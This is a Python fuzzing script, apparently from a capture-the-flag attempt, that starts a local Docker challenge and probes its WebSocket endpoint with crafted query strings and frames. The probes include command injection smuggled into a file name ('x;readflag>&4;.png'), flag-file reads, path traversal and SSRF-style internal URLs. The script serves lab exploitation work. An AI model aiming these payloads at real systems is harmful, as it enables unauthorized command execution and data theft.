#!/usr/bin/env python3
from __future__ import annotations

import base64
import importlib.util
import json
import os
import socket
import time
from pathlib import Path
from urllib.parse import quote


CHAL = Path(__file__).resolve().parents[2]
ATTEMPT = Path(__file__).resolve().parent
OUT = ATTEMPT / "ws_handshake_query_probe"
BASE_PATH = ATTEMPT / "raw_upgrade_proxy_probe.py"
LOCAL_FLAG = "NHNC{WS_QUERY_LOCAL_FLAG}"


def load_base():
    spec = importlib.util.spec_from_file_location("raw_upgrade_proxy_probe_base", BASE_PATH)
    if spec is None or spec.loader is None:
        raise RuntimeError("cannot load base harness")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    mod.OUT = OUT
    mod.RUNTIME = OUT / "runtime"
    mod.SOCK = OUT / "sock" / "whws.sock"
    mod.NAME = "whcms-codex09-ws-query"
    return mod


def read_available(sock: socket.socket, seconds: float = 1.0) -> bytes:
    sock.setblocking(False)
    deadline = time.time() + seconds
    chunks: list[bytes] = []
    while time.time() < deadline:
        try:
            chunk = sock.recv(8192)
            if not chunk:
                break
            chunks.append(chunk)
        except BlockingIOError:
            time.sleep(0.04)
        except OSError:
            break
    sock.setblocking(True)
    return b"".join(chunks)


def ws_frame(payload: bytes) -> bytes:
    mask = b"QWER"
    n = len(payload)
    if n < 126:
        hdr = b"\x81" + bytes([0x80 | n])
    else:
        hdr = b"\x81\xfe" + n.to_bytes(2, "big")
    return hdr + mask + bytes(b ^ mask[i % 4] for i, b in enumerate(payload))


def do_upgrade(port: int, path: str, payload: bytes = b"", early: bool = False) -> dict:
    key = base64.b64encode(os.urandom(16)).decode()
    req = (
        f"GET {path} HTTP/1.1\r\n"
        "Host: 127.0.0.1\r\n"
        "Connection: Upgrade\r\n"
        "Upgrade: websocket\r\n"
        f"Sec-WebSocket-Key: {key}\r\n"
        "Sec-WebSocket-Version: 13\r\n"
        "\r\n"
    ).encode()
    if early:
        req += payload
    raw = b""
    err = ""
    try:
        with socket.create_connection(("127.0.0.1", port), timeout=4.0) as sock:
            sock.sendall(req)
            raw = read_available(sock, 0.25)
            if payload and not early:
                try:
                    sock.sendall(payload)
                    raw += read_available(sock, 0.35)
                except OSError as exc:
                    err = f"send:{exc!r}"
    except OSError as exc:
        err = f"connect:{exc!r}"
    text = raw[:1024].decode("utf-8", "replace")
    return {
        "path": path,
        "payload_len": len(payload),
        "early": early,
        "error": err,
        "raw_len": len(raw),
        "raw_text_prefix": text,
        "raw_hex_prefix": raw[:512].hex(),
        "has_101": b" 101 " in raw or b" 101 Switching" in raw,
        "has_ready": b'"type":"ready"' in raw or b'"type": "ready"' in raw,
        "has_auth_required": b"auth required" in raw,
        "has_not_allowed": b"not allowed" in raw,
        "has_unknown_type": b"unknown type" in raw,
        "has_process_ok": b'"type":"process","ok":true' in raw or b'"type": "process", "ok": true' in raw,
        "has_flag": b"NHNC{" in raw or LOCAL_FLAG.encode() in raw,
    }


def normalize_response(row: dict) -> tuple:
    text = row["raw_text_prefix"]
    if "\r\n\r\n" in text:
        text = text.split("\r\n\r\n", 1)[1]
    return (
        row["has_101"],
        row["has_ready"],
        row["has_auth_required"],
        row["has_not_allowed"],
        row["has_unknown_type"],
        row["has_process_ok"],
        row["has_flag"],
        text,
    )


def main() -> int:
    base = load_base()
    base.prepare()
    port = base.free_port()
    proc = base.start_stack(port)
    nonce = f"codex09query{int(time.time())}"
    process_payload = ws_frame(json.dumps({"type": "process", "name": nonce, "folder": nonce}, separators=(",", ":")).encode())
    message_payload = ws_frame(json.dumps({"type": "message", "text": nonce}, separators=(",", ":")).encode())
    enc_flag = quote("/flag.txt", safe="")
    enc_readflag = quote("/readflag", safe="")
    enc_cmd_name = quote("x;readflag>&4;.png", safe="")
    enc_signer = quote("http://127.0.0.1:9100/sign-token", safe=":/?=&")
    query_paths = [
        "/ws",
        "/ws?debug=1",
        "/ws?dev=1",
        "/ws?test=1",
        "/ws?dump=1",
        "/ws?trace=1",
        "/ws?verbose=1",
        "/ws?admin=1",
        "/ws?auth=1",
        "/ws?role=admin",
        "/ws?username=whale",
        "/ws?type=process",
        "/ws?action=process",
        "/ws?op=process",
        "/ws?process=1",
        f"/ws?name={enc_cmd_name}",
        f"/ws?folder={enc_cmd_name}",
        f"/ws?cmd={enc_readflag}",
        f"/ws?command={enc_readflag}",
        f"/ws?exec={enc_readflag}",
        f"/ws?shell={enc_readflag}",
        f"/ws?file={enc_flag}",
        f"/ws?path={enc_flag}",
        f"/ws?filename={enc_flag}",
        f"/ws?read={enc_flag}",
        f"/ws?readfile={enc_flag}",
        f"/ws?download={enc_flag}",
        f"/ws?url={enc_signer}",
        f"/ws?target={enc_signer}",
        f"/ws?proxy={enc_signer}",
        "/ws?secret=signer_secret",
        "/ws?private=uov_private",
        "/ws?token=1",
        "/ws?source=1",
    ]
    query_paths.extend([
        "/ws?debug=1&file=/flag.txt",
        "/ws?debug=1&cmd=/readflag",
        "/ws?type=process&name=x%3Breadflag%3E%264%3B.png",
        "/ws?url=http://127.0.0.1:9100/sign-token&debug=1",
        "/ws?../../flag.txt",
        "/ws?/flag.txt",
        "/ws#debug",
    ])
    # preserve order, remove duplicates
    seen = set()
    query_paths = [p for p in query_paths if not (p in seen or seen.add(p))]
    rows = []
    try:
        base.wait_ready(proc, port)
        baseline = {
            "handshake": do_upgrade(port, "/ws"),
            "message": do_upgrade(port, "/ws", message_payload),
            "process": do_upgrade(port, "/ws", process_payload),
            "early_process": do_upgrade(port, "/ws", process_payload, early=True),
        }
        base_norm = {k: normalize_response(v) for k, v in baseline.items()}
        for path in query_paths:
            h = do_upgrade(port, path)
            p = do_upgrade(port, path, process_payload)
            ep = do_upgrade(port, path, process_payload, early=True)
            row = {
                "path": path,
                "handshake": h,
                "process": p,
                "early_process": ep,
                "differs": {
                    "handshake": normalize_response(h) != base_norm["handshake"],
                    "process": normalize_response(p) != base_norm["process"],
                    "early_process": normalize_response(ep) != base_norm["early_process"],
                },
                "flag": h["has_flag"] or p["has_flag"] or ep["has_flag"],
                "process_ok": h["has_process_ok"] or p["has_process_ok"] or ep["has_process_ok"],
            }
            rows.append(row)
    finally:
        base.run(["docker", "rm", "-f", base.NAME], timeout=20)
        try:
            proc.wait(timeout=10)
        except Exception:
            proc.kill()
    interesting = [
        r for r in rows
        if r["flag"] or r["process_ok"] or any(r["differs"].values())
    ]
    summary = {
        "nonce": nonce,
        "path_count": len(query_paths),
        "interesting_count": len(interesting),
        "flag_paths": [r["path"] for r in rows if r["flag"]],
        "process_ok_paths": [r["path"] for r in rows if r["process_ok"]],
        "interesting_paths": [
            {
                "path": r["path"],
                "differs": r["differs"],
                "handshake_prefix": r["handshake"]["raw_text_prefix"][:200],
                "process_prefix": r["process"]["raw_text_prefix"][:240],
                "early_prefix": r["early_process"]["raw_text_prefix"][:240],
            }
            for r in interesting[:120]
        ],
    }
    OUT.mkdir(parents=True, exist_ok=True)
    (OUT / "report.json").write_text(json.dumps({"summary": summary, "rows": rows}, indent=2) + "\n")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
